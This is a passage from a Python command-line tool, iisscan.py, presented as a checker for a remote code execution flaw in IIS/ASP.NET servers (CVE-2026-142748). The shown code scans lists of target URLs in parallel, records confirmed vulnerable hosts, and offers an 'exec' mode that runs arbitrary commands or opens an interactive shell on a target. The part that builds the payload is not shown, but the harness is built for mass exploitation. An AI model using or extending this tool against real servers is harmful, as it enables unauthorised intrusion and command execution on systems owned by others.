            getattr(args, "probe_timeout", Config.PROBE_TIMEOUT)))
        print()

        for path in [args.output,
                     args.suspicious_output if args.verify_rce else None]:
            if path:
                try:
                    with open(path, "w", encoding="utf-8"):
                        pass
                except OSError as exc:
                    raise SystemExit("Cannot write {}: {}".format(path, exc))

        vulnerable = []
        suspicious = []
        clean = []
        errors = []
        lock = threading.Lock()
        started = time.time()

        def _record(path, url):
            try:
                with open(path, "a", encoding="utf-8") as fp:
                    fp.write(url + "\n")
            except OSError:
                pass

        def worker(target, target_idx):
            local = argparse.Namespace(**vars(args))
            local.target = target
            if local.nonce is None:
                local.nonce = uuid.uuid4().hex[:8]

            prober = Prober(local)
            try:
                result = prober.probe(quiet=True)
            except (Exception, SystemExit) as exc:
                result = ProbeResult(error="{}: {}".format(
                    type(exc).__name__, exc))

            prefix = "[{:4d}/{}]".format(target_idx + 1, len(targets))

            if not result.vulnerable:
                with lock:
                    if result.error:
                        errors.append((target, result.error))
                        print(Output._paint(prefix, Output.CYAN)
                              + " " + Output._paint("ERROR", Output.YELLOW)
                              + " " + target
                              + "  (" + result.error + ")")
                    else:
                        clean.append(target)
                        print(Output._paint(prefix, Output.CYAN)
                              + " " + Output._paint("clean", Output.GREEN)
                              + " " + target)
                    sys.stdout.flush()
                return

            if args.verify_rce:
                runner = ShellRunner(local, prober)
                verified, _, verr = CommandHandlers._verify_rce(
                    local, result.landing_path, runner)

                with lock:
                    if verified:
                        vulnerable.append(target)
                        machine = result.machine_name or "?"
                        print(Output._paint(prefix, Output.CYAN)
                              + " " + Output._paint(
                                  "CONFIRMED", Output.RED, Output.BOLD)
                              + " " + target
                              + "  [machine=" + machine + "]")
                        if args.output:
                            _record(args.output, target)
                    else:
                        suspicious.append((target, verr or "verify failed"))
                        print(Output._paint(prefix, Output.CYAN)
                              + " " + Output._paint("SUSP", Output.YELLOW)
                              + " " + target
                              + "  (" + (verr or "verify failed") + ")")
                        if args.suspicious_output:
                            _record(args.suspicious_output, target)
                    sys.stdout.flush()
            else:
                with lock:
                    vulnerable.append(target)
                    machine = result.machine_name or "?"
                    print(Output._paint(prefix, Output.CYAN)
                          + " " + Output._paint("VULN ", Output.RED, Output.BOLD)
                          + " " + target
                          + "  [" + machine + " @ " +
                          (result.landing_path or "?") + "]")
                    if args.output:
                        _record(args.output, target)
                    sys.stdout.flush()

        interrupted = False
        try:
            with ThreadPoolExecutor(max_workers=args.workers) as pool:
                futures = [pool.submit(worker, t, i)
                           for i, t in enumerate(targets)]
                try:
                    for future in futures:
                        future.result()
                except KeyboardInterrupt:
                    Output.caution("Interrupted — finishing in-flight...")
                    interrupted = True
        except KeyboardInterrupt:
            interrupted = True

        elapsed = time.time() - started
        print()
        if interrupted:
            Output.caution("=== PARTIAL SUMMARY (interrupted) ===")
        else:
            Output.ok("=== BATCH SUMMARY ===")

        if args.verify_rce:
            Output.ok("Confirmed RCE : {}".format(len(vulnerable)))
            if suspicious:
                Output.caution("Suspicious   : {}".format(len(suspicious)))
        else:
            Output.ok("Vulnerable : {}".format(len(vulnerable)))

        Output.info("Clean : {}".format(len(clean)))
        if errors:
            Output.caution("Errors : {}".format(len(errors)))
        Output.info("Elapsed : {:.0f}s ({:.1f}m)".format(
            elapsed, elapsed / 60.0))

        if args.output and vulnerable:
            Output.ok("Saved to : {}  ({} URLs)".format(
                args.output, len(vulnerable)))
        if args.verify_rce and args.suspicious_output and suspicious:
            Output.caution("Suspicious : {}  ({} URLs)".format(
                args.suspicious_output, len(suspicious)))

        if errors:
            print()
            Output.caution("Errored targets:")
            for t, e in errors[:10]:
                print("  - {} ({})".format(t, e))
            if len(errors) > 10:
                Output.caution("... and {} more".format(len(errors) - 10))

        return 0 if vulnerable else 1


def build_cli() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="iisscan.py",
        description="IIS/ASP.NET RCE Checker (CVE-2026-142748)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Examples:\n"
               "  python iisscan.py check --target http://192.0.2.10\n"
               "  python iisscan.py exec  --target http://192.0.2.10 --cmd whoami\n"
               "  python iisscan.py exec  --target http://192.0.2.10 --shell\n"
               "  python iisscan.py batch -f targets.txt -o vuln.txt -w 10\n"
               "  python iisscan.py batch -f targets.txt -o confirmed.txt "
               "--verify-rce --suspicious-output suspicious.txt -w 10\n"
               "\n" + FULL_DISCLAIMER + "\n",
    )
    sub = parser.add_subparsers(dest="mode", required=True)

    def add_common_options(p: argparse.ArgumentParser,
                           batch_mode: bool = False):
        if batch_mode:
            p.add_argument("-f", "--targets-file", required=True, metavar="FILE",
                           help="File with target URLs (one per line)")
            p.add_argument("-o", "--output", metavar="FILE",
                           help="Write vulnerable/confirmed URLs here")
            p.add_argument("-w", "--workers", type=int, default=5,
                           help="Parallel workers (default 5)")
            p.add_argument("--limit", type=int, default=None,
                           help="Process only first N targets")
            p.add_argument("--verify-rce", action="store_true",
                           help="Confirm RCE via exec probe after check")
            p.add_argument("--suspicious-output", metavar="FILE",
                           help="check passed but exec failed → here")
            p.add_argument("--read-retries", type=int, default=3,
                           help="Exec read-back retries (default 3)")
            p.add_argument("--read-delay", type=float, default=0.5,
                           help="Delay between retries (default 0.5s)")
        else:
            p.add_argument("--target", required=True,
                           help="Target URL, e.g. http://192.0.2.10")

        p.add_argument("--technique",
                       choices=("universal", "page", "page-cookieless"),
                       default="universal",
                       help="universal / page / page-cookieless")
        p.add_argument("--page", help="Page path for page techniques")
        p.add_argument("--page-path", help="Relative page path for universal")
        p.add_argument("--winsxs", action="append", metavar="DIR",
                       help="WinSxS directory (repeatable)")
        p.add_argument("--winsxs-file", metavar="PATH",
                       help="Custom candidate list file")
        p.add_argument("--base-path", default="/",
                       help="App virtual directory (default /)")
        p.add_argument("--nonce", help="8-character lowercase hex nonce")
        p.add_argument("--max-segment", type=int,
                       default=Config.URI_SEG_LIMIT,
                       help="UrlSegmentMaxLength (default 260)")
        p.add_argument("--dots", type=int, default=Config.DOT_COUNT,
                       help="Number of '...' segments (default 8)")
        p.add_argument("--timeout", type=float, default=Config.DEFAULT_TIMEOUT,
                       help="Request timeout (default 15s)")
        p.add_argument("--probe-timeout", type=float,
                       default=Config.PROBE_TIMEOUT,
                       help="Max seconds per target probe (default 120)")
        p.add_argument("--max-probe-failures", type=int,
                       default=Config.MAX_PROBE_FAILURES,
                       help="Stop after N total network failures per probe (default 8)")
        p.add_argument("--probe-retries", type=int,
                       default=Config.PROBE_REQUEST_RETRIES,
                       help="Per-request retries during probe (default 1)")
        p.add_argument("--verify-tls", action="store_true",
                       help="Enable TLS certificate verification")
        p.add_argument("--insecure", action="store_true",
                       help=argparse.SUPPRESS)
        p.add_argument("--proxy", help="HTTP proxy host:port")
        p.add_argument("--verbose", action="store_true")
        p.add_argument("--dry-run", action="store_true",
                       help="Print request paths only")
        p.add_argument("--stop-on-first", action="store_true",
                       help="Stop after first failed candidate")

    p_check = sub.add_parser("check", help="Check for vulnerability")
    add_common_options(p_check)
    p_check.set_defaults(handler=CommandHandlers.check)

    p_exec = sub.add_parser("exec", help="Run a command or enter shell")
    add_common_options(p_exec)
    p_exec.add_argument("--cmd", help="Command to execute")
    p_exec.add_argument("--shell", action="store_true",
                        help="Enter interactive shell")
    p_exec.add_argument("--read-retries", type=int, default=3,
                        help="Read-back retries (default 3)")
    p_exec.add_argument("--read-delay", type=float, default=0.5,
                        help="Delay between retries (default 0.5s)")
    p_exec.set_defaults(handler=CommandHandlers.exec)

    p_batch = sub.add_parser("batch",
                              help="Batch check: file → file (parallel)")
    add_common_options(p_batch, batch_mode=True)
    p_batch.set_defaults(handler=CommandHandlers.batch)

    return parser


def main(argv: Optional[List[str]] = None) -> int:
    args = build_cli().parse_args(argv)

    show_banner()

    if (getattr(args, "technique", None) in ("page", "page-cookieless")
            and not getattr(args, "page", None)):
        raise SystemExit(
            "--technique {} requires --page (e.g. --page /v.aspx)".format(
                args.technique))

    if (getattr(args, "nonce", None)
            and not re.fullmatch(r"[0-9a-f]{8}", args.nonce)):
        raise SystemExit("--nonce must be 8 lowercase hex characters")

    if (args.mode == "batch" and getattr(args, "verify_rce", False)
            and getattr(args, "dry_run", False)):
        raise SystemExit("--verify-rce and --dry-run are incompatible")

    if args.mode == "batch" and getattr(args, "workers", 0) > 20:
        Output.caution("Workers={} is aggressive".format(args.workers))

    try:
        return args.handler(args)
    except NetworkError as exc:
        Output.fail(str(exc))
        return 1
    except KeyboardInterrupt:
        Output.caution("Interrupted")
        return 130
    except OSError as exc:
        Output.fail("System error: {}".format(exc))
        return 1


if __name__ == "__main__":
    sys.exit(main())
